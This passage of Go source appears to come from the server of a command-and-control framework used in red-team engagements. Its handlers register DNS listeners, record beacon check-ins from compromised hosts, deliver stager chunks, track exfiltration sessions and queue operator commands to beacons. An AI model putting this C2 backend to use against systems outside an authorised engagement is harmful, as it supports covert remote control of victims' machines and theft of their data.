func (api *APIServer) handleDeleteOperator(w http.ResponseWriter, r *http.Request) {
	// Only admins can delete operators
	role := r.Header.Get("X-Operator-Role")
	if role != "admin" {
		api.sendError(w, http.StatusForbidden, "insufficient permissions")
		return
	}

	vars := mux.Vars(r)
	operatorID := vars["id"]

	// Prevent deleting yourself
	currentOperatorID := r.Header.Get("X-Operator-ID")
	if currentOperatorID == operatorID {
		api.sendError(w, http.StatusBadRequest, "cannot delete your own account")
		return
	}

	// Get operator info for audit log
	operator, err := api.db.GetOperator(operatorID)
	if err != nil {
		api.sendError(w, http.StatusNotFound, "operator not found")
		return
	}

	// Delete operator
	if err := api.db.DeleteOperator(operatorID); err != nil {
		if errors.Is(err, ErrLastActiveAdmin) {
			api.sendError(w, http.StatusBadRequest, err.Error())
			return
		}
		api.sendError(w, http.StatusInternalServerError, "failed to delete operator")
		return
	}

	// Log audit event
	api.db.LogAuditEvent(currentOperatorID, "operator_deleted", "operator", operatorID,
		fmt.Sprintf("Deleted operator: %s", operator.Username), r.RemoteAddr)

	api.sendSuccess(w, "operator deleted successfully", nil)
}

// handleToggleOperatorStatus enables/disables an operator account
func (api *APIServer) handleToggleOperatorStatus(w http.ResponseWriter, r *http.Request) {
	// Only admins can toggle operator status
	role := r.Header.Get("X-Operator-Role")
	if role != "admin" {
		api.sendError(w, http.StatusForbidden, "insufficient permissions")
		return
	}

	vars := mux.Vars(r)
	operatorID := vars["id"]

	// Prevent disabling yourself
	currentOperatorID := r.Header.Get("X-Operator-ID")
	if currentOperatorID == operatorID {
		api.sendError(w, http.StatusBadRequest, "cannot disable your own account")
		return
	}

	var req struct {
		Active bool `json:"active"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	// Get operator info
	operator, err := api.db.GetOperator(operatorID)
	if err != nil {
		api.sendError(w, http.StatusNotFound, "operator not found")
		return
	}

	// Update status
	if err := api.db.SetOperatorActive(operatorID, req.Active); err != nil {
		if errors.Is(err, ErrLastActiveAdmin) {
			api.sendError(w, http.StatusBadRequest, err.Error())
			return
		}
		api.sendError(w, http.StatusInternalServerError, "failed to update operator status")
		return
	}

	// Log audit event
	status := "disabled"
	if req.Active {
		status = "enabled"
	}
	api.db.LogAuditEvent(currentOperatorID, "operator_status_changed", "operator", operatorID,
		fmt.Sprintf("%s operator: %s", status, operator.Username), r.RemoteAddr)

	api.sendSuccess(w, fmt.Sprintf("operator %s successfully", status), nil)
}

// DNS Server Management Endpoints

// handleListDNSServers returns all registered DNS servers
func (api *APIServer) handleListDNSServers(w http.ResponseWriter, r *http.Request) {
	scope, ok := api.engagementScopeError(w, r)
	if !ok {
		return
	}
	servers, err := api.db.GetDNSServers()
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve DNS servers")
		return
	}

	if scope != "" {
		filtered := servers[:0]
		for _, server := range servers {
			var n int
			if api.db.db.QueryRow(`SELECT COUNT(*) FROM dns_servers WHERE id=? AND engagement_id=?`, server.ID, scope).Scan(&n) == nil && n > 0 {
				filtered = append(filtered, server)
			}
		}
		servers = filtered
	}

	// Attach the assignment and the last reported state to each listener, so the page
	// needs one request rather than one per listener.
	enriched := make([]map[string]interface{}, 0, len(servers))
	for _, server := range servers {
		assigned, err := api.db.GetAssignedHTTPProfileNames(server.ID)
		if err != nil {
			assigned = []string{}
		}
		enriched = append(enriched, map[string]interface{}{
			"server":             server,
			"assigned_profiles":  assigned,
			"reported_listeners": api.db.GetDNSServerHTTPListeners(server.ID),
		})
	}

	api.sendJSON(w, map[string]interface{}{
		"servers":   servers,
		"listeners": enriched,
	})
}

// handleDNSServerCheckin processes check-in from a DNS server
func (api *APIServer) handleDNSServerCheckin(w http.ResponseWriter, r *http.Request) {
	var req DNSServerCheckinRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	// The server reports which listeners it is actually serving in its free-form
	// stats. Recording it is what lets the listener page show reality rather than
	// intent, and it needs no new check-in field.
	if raw, ok := req.Stats["http_listeners"]; ok {
		if encoded, err := json.Marshal(raw); err == nil {
			if err := api.db.SetDNSServerHTTPListeners(dnsServerID, string(encoded)); err != nil {
				fmt.Printf("[API] Warning: %v\n", err)
			}
		}
	}

	// Update check-in time and detect if this is first checkin
	isFirstCheckin, err := api.db.UpdateDNSServerCheckin(dnsServerID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to update check-in")
		return
	}

	// Get pending stager cache tasks for this DNS server
	pendingCaches, err := api.db.GetPendingStagerCaches(dnsServerID)
	if err != nil {
		fmt.Printf("[API] Warning: Failed to get pending caches for %s: %v\n", dnsServerID, err)
		pendingCaches = []PendingStagerCache{}
	}

	// Build response with cache tasks
	cacheTasks := make([]map[string]interface{}, 0)
	var cacheIDs []int

	for _, cache := range pendingCaches {
		cacheTasks = append(cacheTasks, map[string]interface{}{
			"client_binary_id": cache.ClientBinaryID,
			"total_chunks":     cache.TotalChunks,
			"chunks":           cache.Chunks,
		})
		cacheIDs = append(cacheIDs, cache.ID)
	}

	// Mark caches as delivered
	if len(cacheIDs) > 0 {
		if err := api.db.MarkStagerCacheDelivered(cacheIDs); err != nil {
			fmt.Printf("[API] Warning: Failed to mark caches as delivered: %v\n", err)
		} else {
			fmt.Printf("[API] Sent %d cache task(s) to DNS server %s\n", len(cacheIDs), dnsServerID)
		}
	}

	// Domain updates are now managed per-beacon via the operator dashboard.
	// New DNS server domains are NOT auto-pushed to existing beacons.
	// Operators add domains to specific beacons via GET/PUT/POST /api/beacons/{id}/domains.
	if isFirstCheckin {
		fmt.Printf("[Archon] New DNS server registered: %s. Domain available for per-beacon assignment via dashboard.\n", dnsServerID)
	}

	// Check for pending domain updates
	pendingDomains, err := api.db.GetPendingDomainUpdates(dnsServerID)
	if err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to get pending domain updates: %v\n", err)
		}
		pendingDomains = nil
	}

	// If domain updates exist, mark them as delivered
	if len(pendingDomains) > 0 {
		if err := api.db.MarkDomainUpdateDelivered(dnsServerID); err != nil {
			fmt.Printf("[API] Warning: Failed to mark domain updates as delivered: %v\n", err)
		} else {
			fmt.Printf("[API] Sent domain update to DNS server %s: %v\n", dnsServerID, pendingDomains)
		}
	}

	// Get recently completed exfil sessions (last 5 minutes) to sync distributed progress
	completedExfilSessions, err := api.db.GetCompletedExfilSessionsForSync(5 * time.Minute)
	if err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to get completed exfil sessions: %v\n", err)
		}
		completedExfilSessions = []string{}
	}

	// Get pending missing chunk requests (tasks/exfils waiting for data)
	missingChunkRequests, err := api.db.GetPendingMissingChunks(5 * time.Minute)
	if err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to get missing chunk requests: %v\n", err)
		}
		missingChunkRequests = []MissingChunkRequest{}
	}

	// Collect known build formats so DNS servers can decode formatted CHK queries
	buildFormats, fmtErr := api.db.GetDistinctBuildFormats()
	if fmtErr != nil {
		fmt.Printf("[API] Warning: Failed to get build formats: %v\n", fmtErr)
		buildFormats = []string{}
	}

	// Collect per-build phase configs so DNS servers can return correct A-record IPs
	// from the very first query without waiting for async ReportBeacon round-trip
	buildPhaseConfigs, bpcErr := api.db.GetBuildPhaseConfigs()
	if bpcErr != nil {
		fmt.Printf("[API] Warning: Failed to get build phase configs: %v\n", bpcErr)
		buildPhaseConfigs = map[string]BuildPhaseConfig{}
	}

	// Send response with pending caches and domain updates
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{
		"success":                  true,
		"message":                  "check-in recorded",
		"pending_caches":           cacheTasks,
		"domain_updates":           pendingDomains,
		"completed_exfil_sessions": completedExfilSessions,
		"missing_chunk_requests":   missingChunkRequests,
		"build_formats":            buildFormats,
		"build_phase_configs":      buildPhaseConfigs,
		"data": map[string]interface{}{
			"dns_server_id":    dnsServerID,
			"timestamp":        time.Now(),
			"is_first_checkin": isFirstCheckin,
		},
	})
}

// Beacon Management Endpoints

// getDNSServerDomain returns the domain for a DNS server ID, using a 60-second cache
// to avoid repeated DB queries on every beacon report.
func (api *APIServer) getDNSServerDomain(serverID string) string {
	api.dnsServerDomainCacheMu.RLock()
	if time.Since(api.dnsServerDomainCacheTime) < 60*time.Second {
		if domain, ok := api.dnsServerDomainCache[serverID]; ok {
			api.dnsServerDomainCacheMu.RUnlock()
			return domain
		}
	}
	api.dnsServerDomainCacheMu.RUnlock()

	// Refresh cache
	servers, err := api.db.GetDNSServers()
	if err != nil {
		return "unknown"
	}

	api.dnsServerDomainCacheMu.Lock()
	api.dnsServerDomainCache = make(map[string]string)
	for _, server := range servers {
		api.dnsServerDomainCache[server.ID] = server.Domain
	}
	api.dnsServerDomainCacheTime = time.Now()
	domain, ok := api.dnsServerDomainCache[serverID]
	api.dnsServerDomainCacheMu.Unlock()

	if ok {
		return domain
	}
	return "unknown"
}

// handleBeaconReport processes a beacon report from a DNS server
func (api *APIServer) handleBeaconReport(w http.ResponseWriter, r *http.Request) {
	var req BeaconReportRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Failed to decode beacon report: %v\n", err)
		}
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	if api.config.Debug {
		fmt.Printf("[API] Beacon report received: %s from DNS server %s\n", req.Beacon.ID, dnsServerID)
		fmt.Printf("[API]    Hostname: %s, User: %s, OS: %s, IP: %s\n",
			req.Beacon.Hostname, req.Beacon.Username, req.Beacon.OS, req.Beacon.IPAddress)
		fmt.Printf("[API]    FirstSeen: %v, LastSeen: %v\n", req.Beacon.FirstSeen, req.Beacon.LastSeen)
	}

	// Check if beacon_name is actually a build ID
	var resolvedBuildID string
	switch {
	case strings.HasPrefix(req.Beacon.BeaconName, wraithBeaconPrefix):
		// Externally built beacon: its template arrives at runtime in CHK_META.
		// Number each distinct layout so operators get a stable WRAITH#N; the
		// beacon never learns the number.
		if req.Beacon.PayloadFormat != "" {
			if id, err := api.db.RegisterWraithConfig(req.Beacon.PayloadFormat); err == nil {
				req.Beacon.BeaconName = fmt.Sprintf("%s%d", wraithBeaconPrefix, id)
			}
		} else {
			// Plain CHK carries no template; keep any number already assigned.
			req.Beacon.BeaconName = ""
		}
	case req.Beacon.BeaconName != "":
		if buildConfig, _ := api.db.GetBuildConfigByBuildID(req.Beacon.BeaconName); buildConfig.BinaryID != "" {
			resolvedBuildID = req.Beacon.BeaconName
			if origName, _ := buildConfig.Extra["beacon_name"].(string); origName != "" {
				req.Beacon.BeaconName = origName
			} else {
				req.Beacon.BeaconName = ""
			}
			if pf, _ := buildConfig.Extra["payload_format"].(string); pf != "" && req.Beacon.PayloadFormat == "" {
				req.Beacon.PayloadFormat = pf
			}
			if api.config.Debug {
				fmt.Printf("[API] Resolved build ID %s for beacon %s\n", resolvedBuildID, req.Beacon.ID)
			}
		}
	}

	err := api.db.UpsertBeacon(
		req.Beacon.ID,
		req.Beacon.Hostname,
		req.Beacon.Username,
		req.Beacon.OS,
		req.Beacon.Arch,
		req.Beacon.IPAddress,
		dnsServerID,
		req.Beacon.FirstSeen,
		req.Beacon.LastSeen,
		req.Beacon.BeaconName,
		req.Beacon.PayloadFormat,
		req.Beacon.Encoding,
		resolvedBuildID,
		req.Beacon.RegistrationStage,
	)

	if err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Error storing beacon: %v\n", err)
		}
		api.sendError(w, http.StatusInternalServerError, "failed to register beacon")
		return
	}

	// Record that this beacon contacted this DNS server
	// Get the DNS domain for this server (cached to avoid N+1 DB queries)
	dnsDomain := api.getDNSServerDomain(dnsServerID)

	// Record the contact against the transport it actually arrived on. A beacon
	// that reached this listener over HTTP is not a DNS contact, and a dual beacon
	// is both: writing one row either way is what made the dashboard show a
	// transport the beacon was not using.
	transport := strings.ToLower(strings.TrimSpace(req.Transport))
	if transport == "" {
		// Older listeners do not send the transport. Fall back to what the
		// dashboard recorded for this beacon (a transport push or a build), so an
		// HTTP beacon's contact is not filed as a DNS one.
		transport = api.db.GetBeaconTransport(req.Beacon.ID)
		if transport == "" {
			transport = "dns"
		}
	}

	// Track beacon DNS contact (async, don't fail the response if this errors)
	if transport != "http" {
		go func(beaconID, serverID, domain string) {
			if err := api.db.RecordBeaconDNSContact(beaconID, serverID, domain); err != nil {
				if api.config.Debug {
					fmt.Printf("[API] Warning: Failed to record beacon DNS contact: %v\n", err)
				}
			}
		}(req.Beacon.ID, dnsServerID, dnsDomain)
	}

	// A report from the transport an operator asked for is the confirmation that
	// the change landed; until then the dashboard shows it as pending.
	go func(beaconID, reported string) {
		if err := api.db.ConfirmBeaconTransport(beaconID, reported); err != nil && api.config.Debug {
			fmt.Printf("[API] Warning: failed to confirm transport for %s: %v\n", beaconID, err)
		}
	}(req.Beacon.ID, transport)

	if transport == "http" || transport == "dual" {
		go func(beaconID, serverID, listener string) {
			if err := api.db.RecordBeaconHTTPContact(beaconID, serverID, listener); err != nil {
				if api.config.Debug {
					fmt.Printf("[API] Warning: Failed to record beacon HTTP contact: %v\n", err)
				}
			}
		}(req.Beacon.ID, dnsServerID, req.ListenerName)
	}

	if api.config.Debug {
		fmt.Printf("[API] Beacon %s stored successfully from DNS server %s\n",
			req.Beacon.ID, dnsServerID)
	}

	// Broadcast beacon update to WebSocket clients
	wsPayload := map[string]interface{}{
		"id":         req.Beacon.ID,
		"hostname":   req.Beacon.Hostname,
		"username":   req.Beacon.Username,
		"os":         req.Beacon.OS,
		"ip_address": req.Beacon.IPAddress,
		"last_seen":  req.Beacon.LastSeen,
	}
	if req.Beacon.RegistrationStage != nil {
		wsPayload["registration_stage"] = *req.Beacon.RegistrationStage
	}
	BroadcastBeaconUpdate(wsPayload)

	responseData := map[string]interface{}{
		"beacon_id":     req.Beacon.ID,
		"dns_server_id": dnsServerID,
	}

	// Include phase config from build config so DNS server can cache per-beacon IPs
	if resolvedBuildID != "" {
		if buildConfig, _ := api.db.GetBuildConfigByBuildID(resolvedBuildID); buildConfig.BinaryID != "" {
			phaseConfig := map[string]interface{}{}
			hasPhase := false

			if regPhase, ok := buildConfig.Extra["registration_phase"].(map[string]interface{}); ok {
				if qt, ok := regPhase["query_type"].(string); ok {
					phaseConfig["reg_query_type"] = qt
				}
				if enc, ok := regPhase["encrypted"].(bool); ok {
					phaseConfig["reg_encrypted"] = enc
				}
				if ip, ok := regPhase["a_record_ack_ip"].(string); ok && ip != "" {
					phaseConfig["reg_ack_ip"] = ip
				}
				hasPhase = true
			}
			if pollPhase, ok := buildConfig.Extra["poll_phase"].(map[string]interface{}); ok {
				if qt, ok := pollPhase["query_type"].(string); ok {
					phaseConfig["poll_query_type"] = qt
				}
				if enc, ok := pollPhase["encrypted"].(bool); ok {
					phaseConfig["poll_encrypted"] = enc
				}
				if ip, ok := pollPhase["a_record_ack_ip"].(string); ok && ip != "" {
					phaseConfig["poll_ack_ip"] = ip
				}
				if ip, ok := pollPhase["a_record_task_ip"].(string); ok && ip != "" {
					phaseConfig["poll_task_ip"] = ip
				}
				if secs, ok := pollPhase["txt_follow_up_secs"].(float64); ok {
					phaseConfig["txt_follow_up_secs"] = int(secs)
				}
				hasPhase = true
			}
			if exfilPhase, ok := buildConfig.Extra["data_exfil_phase"].(map[string]interface{}); ok {
				if qt, ok := exfilPhase["query_type"].(string); ok {
					phaseConfig["exfil_query_type"] = qt
				}
				if enc, ok := exfilPhase["encrypted"].(bool); ok {
					phaseConfig["exfil_encrypted"] = enc
				}
				if ip, ok := exfilPhase["a_record_ack_ip"].(string); ok && ip != "" {
					phaseConfig["exfil_ack_ip"] = ip
				}
				hasPhase = true
			}

			if hasPhase {
				responseData["phase_config"] = phaseConfig
			}
		}
	}

	api.sendSuccess(w, "beacon registered", responseData)
}

// handleBeaconStatusUpdate handles lightweight status updates from DNS servers
func (api *APIServer) handleBeaconStatusUpdate(w http.ResponseWriter, r *http.Request) {
	var req struct {
		BeaconID    string `json:"beacon_id"`
		Status      string `json:"status"`
		DNSServerID string `json:"dns_server_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request")
		return
	}

	if req.BeaconID == "" || req.Status == "" {
		api.sendError(w, http.StatusBadRequest, "beacon_id and status required")
		return
	}

	if err := api.db.UpdateBeaconStatus(req.BeaconID, req.Status); err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to update status")
		return
	}

	BroadcastBeaconUpdate(map[string]interface{}{
		"id":     req.BeaconID,
		"status": req.Status,
	})

	api.sendSuccess(w, "status updated", nil)
}

// handleDNSServerLogs receives forwarded log entries from DNS servers
func (api *APIServer) handleDNSServerLogs(w http.ResponseWriter, r *http.Request) {
	var req struct {
		DNSServerID string `json:"dns_server_id"`
		Entries     []struct {
			Timestamp string `json:"timestamp"`
			Level     string `json:"level"`
			Message   string `json:"message"`
		} `json:"entries"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request")
		return
	}

	for i := range req.Entries {
		// Treat peer-supplied severity as an enum, never as display markup.
		req.Entries[i].Level = normalizeLogLevel(req.Entries[i].Level)
		entry := req.Entries[i]
		msg := fmt.Sprintf("[DNS:%s] %s", req.DNSServerID, entry.Message)
		LogInfo("%s", msg)
		BroadcastLog(entry.Level, msg)
	}

	if req.DNSServerID != "" && len(req.Entries) > 0 {
		writeDNSServerLog(req.DNSServerID, req.Entries)
	}

	api.sendSuccess(w, "logs received", map[string]int{"count": len(req.Entries)})
}

// handleListBeacons returns all beacons across all DNS servers
func (api *APIServer) handleListBeacons(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	// Parse pagination parameters
	limit := 50 // default page size
	if limitStr := r.URL.Query().Get("limit"); limitStr != "" {
		if l, err := strconv.Atoi(limitStr); err == nil && l > 0 && l <= 500 {
			limit = l
		}
	}

	offset := 0
	if offsetStr := r.URL.Query().Get("offset"); offsetStr != "" {
		if o, err := strconv.Atoi(offsetStr); err == nil && o >= 0 {
			offset = o
		}
	}

	// Get all beacons - history is preserved, beacons shown regardless of last_seen time
	// Frontend determines online/offline status based on last_seen timestamp
	beacons, err := api.db.GetAllBeaconsPaginated(limit, offset)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve beacons")
		return
	}

	// Get total count for pagination metadata
	total, err := api.db.CountAllBeacons()
	if err != nil {
		// Log error but continue with partial response
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to count beacons: %v\n", err)
		}
		total = len(beacons) // fallback to current page size
	}

	if scope != "" {
		filtered := beacons[:0]
		for _, b := range beacons {
			var n int
			if api.db.db.QueryRow(`SELECT COUNT(*) FROM beacons WHERE id=? AND engagement_id=?`, b.ID, scope).Scan(&n) == nil && n > 0 {
				filtered = append(filtered, b)
			}
		}
		beacons = filtered
		_ = api.db.db.QueryRow(`SELECT COUNT(*) FROM beacons WHERE engagement_id=?`, scope).Scan(&total)
	}

	// Canonical envelope: `data` is the collection clients should read. `beacons`
	// is kept for existing consumers and the web UI. New surfaces (the MCP server)
	// should depend only on data/meta.
	api.sendJSON(w, map[string]interface{}{
		"success": true,
		"data":    beacons,
		"beacons": beacons,
		"pagination": map[string]interface{}{
			"total":  total,
			"limit":  limit,
			"offset": offset,
			"count":  len(beacons),
		},
	})
}

// handleGetBeacon returns details for a specific beacon
func (api *APIServer) handleGetBeacon(w http.ResponseWriter, r *http.Request) {
	scope, ok := api.engagementScopeError(w, r)
	if !ok {
		return
	}
	vars := mux.Vars(r)
	beaconID := vars["id"]
	if !api.scopedBeaconExists(beaconID, scope) {
		api.sendError(w, http.StatusNotFound, "beacon not found")
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Beacon details requested: %s\n", beaconID)
	}

	beacon, err := api.db.GetBeacon(beaconID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve beacon")
		return
	}

	if beacon.ID == "" {
		api.sendError(w, http.StatusNotFound, "beacon not found")
		return
	}

	if beacon.BuildID != "" {
		if buildConfig, err := api.db.GetBuildConfigByBuildID(beacon.BuildID); err == nil && buildConfig.BinaryID != "" {
			beacon.BuildConfig = &buildConfig
		}
	}

	api.sendJSON(w, beacon)
}

// handleGetBeaconBuildConfig returns the build config for a specific beacon
func (api *APIServer) handleGetBeaconBuildConfig(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	beaconID := vars["id"]

	beacon, err := api.db.GetBeacon(beaconID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve beacon")
		return
	}
	if beacon.ID == "" {
		api.sendError(w, http.StatusNotFound, "beacon not found")
		return
	}

	if beacon.BuildID == "" {
		api.sendJSON(w, map[string]interface{}{"message": "no build ID associated"})
		return
	}

	buildConfig, err := api.db.GetBuildConfigByBuildID(beacon.BuildID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve build config")
		return
	}
	if buildConfig.BinaryID == "" {
		api.sendJSON(w, map[string]interface{}{"message": "build config not found"})
		return
	}

	api.sendJSON(w, buildConfig)
}

// handleGetBeaconHTTPContacts returns the HTTP listeners a beacon has contacted.
func (api *APIServer) handleGetBeaconHTTPContacts(w http.ResponseWriter, r *http.Request) {
	beaconID := mux.Vars(r)["id"]
	contacts, err := api.db.GetBeaconHTTPContacts(beaconID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve HTTP contacts")
		return
	}
	api.sendJSON(w, contacts)
}

// handleGetBeaconDNSContacts returns DNS contact history for a beacon
func (api *APIServer) handleGetBeaconDNSContacts(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	beaconID := vars["id"]

	if api.config.Debug {
		fmt.Printf("[API] Beacon DNS contacts requested: %s\n", beaconID)
	}

	contacts, err := api.db.GetBeaconDNSContacts(beaconID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve DNS contacts")
		return
	}

	api.sendJSON(w, contacts)
}

// Per-Beacon Domain Management Endpoints

func (api *APIServer) handleGetBeaconDomains(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	beaconID := vars["id"]

	domains, err := api.db.GetBeaconDomains(beaconID)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to get beacon domains")
		return
	}

	// Build set of domains already tracked by this beacon
	existingDomains := make(map[string]bool)
	for _, d := range domains {
		existingDomains[d.Domain] = true
	}

	// Add any DNS server domains not already tracked as unchecked entries
	allServers, _ := api.db.GetDNSServers()
	for _, server := range allServers {
		if !existingDomains[server.Domain] {
			domains = append(domains, BeaconDomain{
				Domain: server.Domain,
				Active: false,
			})
		}
	}

	api.sendSuccess(w, "beacon domains retrieved", map[string]interface{}{
		"domains": domains,
	})
}

func (api *APIServer) handleUpdateBeaconDomain(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	beaconID := vars["id"]

	var req struct {
		Domain string `json:"domain"`
		Active bool   `json:"active"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}
	if req.Domain == "" {
		api.sendError(w, http.StatusBadRequest, "domain is required")
		return
	}

	// Ensure domain row exists before toggling — it may only exist in the UI
	// via DNS server merge and not yet in beacon_domains
	if err := api.db.AddBeaconDomain(beaconID, req.Domain); err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to ensure domain exists")
		return
	}

	if err := api.db.SetBeaconDomainActive(beaconID, req.Domain, req.Active); err != nil {
		api.sendError(w, http.StatusBadRequest, err.Error())
		return
	}

	// Queue update_domains task with current active domains
	api.queueDomainUpdateForBeacon(beaconID)

	domains, _ := api.db.GetBeaconDomains(beaconID)
	api.sendSuccess(w, "domain updated — change will be delivered on next beacon check-in", map[string]interface{}{
		"domains": domains,
	})
}

func (api *APIServer) handleAddBeaconDomain(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	beaconID := vars["id"]

	var req struct {
		Domain string `json:"domain"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}
	if req.Domain == "" {
		api.sendError(w, http.StatusBadRequest, "domain is required")
		return
	}

	if err := api.db.AddBeaconDomain(beaconID, req.Domain); err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to add domain")
		return
	}

	api.queueDomainUpdateForBeacon(beaconID)

	domains, _ := api.db.GetBeaconDomains(beaconID)
	api.sendSuccess(w, "domain added — will be delivered on next beacon check-in", map[string]interface{}{
		"domains": domains,
	})
}

// queueDomainUpdateForBeacon creates an update_domains task for the beacon with its active domains
func (api *APIServer) queueDomainUpdateForBeacon(beaconID string) {
	activeDomains, err := api.db.GetActiveBeaconDomains(beaconID)
	if err != nil {
		log.Printf("[DOMAIN] Failed to get active domains for beacon %s: %v", beaconID, err)
		return
	}
	if len(activeDomains) == 0 {
		log.Printf("[DOMAIN] No active domains for beacon %s — skipping task creation", beaconID)
		return
	}
	domainsJSON, err := json.Marshal(activeDomains)
	if err != nil {
		log.Printf("[DOMAIN] Failed to marshal domains for beacon %s: %v", beaconID, err)
		return
	}
	command := fmt.Sprintf("update_domains:%s", string(domainsJSON))
	if _, err := api.db.CreateTask(beaconID, command, ""); err != nil {
		log.Printf("[DOMAIN] Failed to create update_domains task for beacon %s: %v", beaconID, err)
		return
	}
	log.Printf("[DOMAIN] Queued update_domains task for beacon %s with %d domains", beaconID, len(activeDomains))
}

// Task Management Endpoints

// handleCreateTask creates a new task for a beacon
func (api *APIServer) handleCreateTask(w http.ResponseWriter, r *http.Request) {
	var req TaskCreateRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if len(req.Command) > MaxTaskCommandLength {
		api.sendError(w, http.StatusBadRequest,
			fmt.Sprintf("command too long: %d characters (max %d)",
				len(req.Command), MaxTaskCommandLength))
		return
	}

	chunkCount := (len(req.Command) + MaxTaskChunkPayload - 1) / MaxTaskChunkPayload
	if chunkCount > MaxTaskChunks {
		api.sendError(w, http.StatusBadRequest,
			fmt.Sprintf("command requires %d chunks (max %d)", chunkCount, MaxTaskChunks))
		return
	}

	// A dead beacon's record stays behind; queueing to it succeeds and then sits
	// pending forever, which reads like a slow beacon rather than a missing one.
	if !api.requireLiveBeacon(w, req.BeaconID, "a task") {
		return
	}

	operatorID := r.Header.Get("X-Operator-ID")
	username := r.Header.Get("X-Operator-Username")

	// Create task in database
	taskID, err := api.db.CreateTask(req.BeaconID, req.Command, operatorID)
	if err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Failed to create task: %v\n", err)
		}
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to create task: %v", err))
		return
	}

	if api.config.Debug {
		fmt.Printf("[API] Task %s created by %s: '%s' for beacon %s\n",
			taskID, username, req.Command, req.BeaconID)
	}

	// Log task creation
	api.db.LogAuditEvent(operatorID, "task_create", "task", taskID,
		fmt.Sprintf("Created task for beacon %s: %s", req.BeaconID, req.Command), r.RemoteAddr)

	BroadcastTaskUpdate(map[string]interface{}{
		"task_id":   taskID,
		"beacon_id": req.BeaconID,
		"command":   req.Command,
		"status":    "pending",
	})

	api.sendSuccess(w, "task created", map[string]interface{}{
		"task_id":     taskID,
		"beacon_id":   req.BeaconID,
		"command":     req.Command,
		"status":      "pending",
		"chunk_count": chunkCount,
	})
}

// handleListTasks returns all tasks
func (api *APIServer) handleListTasks(w http.ResponseWriter, r *http.Request) {
	scope, scopeErr := api.engagementScope(r)
	if scopeErr != nil {
		api.sendError(w, http.StatusForbidden, scopeErr.Error())
		return
	}
	// Parse pagination parameters
	limit := 100 // default page size
	if limitStr := r.URL.Query().Get("limit"); limitStr != "" {
		if l, err := strconv.Atoi(limitStr); err == nil && l > 0 && l <= 1000 {
			limit = l
		}
	}

	offset := 0
	if offsetStr := r.URL.Query().Get("offset"); offsetStr != "" {
		if o, err := strconv.Atoi(offsetStr); err == nil && o >= 0 {
			offset = o
		}
	}

	// Get paginated tasks
	tasks, err := api.db.GetAllTasksPaginated(limit, offset)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve tasks")
		return
	}

	// Get total count for pagination metadata
	total, err := api.db.CountAllTasks()
	if err != nil {
		// Log error but continue with partial response
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to count tasks: %v\n", err)
		}
		total = len(tasks) // fallback to current page size
	}

	if scope != "" {
		filtered := tasks[:0]
		for _, task := range tasks {
			var n int
			if api.db.db.QueryRow(`SELECT COUNT(*) FROM beacons WHERE id=? AND engagement_id=?`, task.BeaconID, scope).Scan(&n) == nil && n > 0 {
				filtered = append(filtered, task)
			}
		}
		tasks = filtered
		_ = api.db.db.QueryRow(`SELECT COUNT(*) FROM tasks t JOIN beacons b ON b.id=t.beacon_id WHERE b.engagement_id=?`, scope).Scan(&total)
	}

	api.sendJSON(w, map[string]interface{}{
		"tasks": tasks,
		"pagination": map[string]interface{}{
			"total":  total,
			"limit":  limit,
			"offset": offset,
			"count":  len(tasks),
		},
	})
}

// handleGetTask returns details for a specific task
func (api *APIServer) handleGetTask(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	taskID := vars["id"]

	task, err := api.db.GetTaskWithResult(taskID)
	if err != nil {
		if err.Error() == "task not found" {
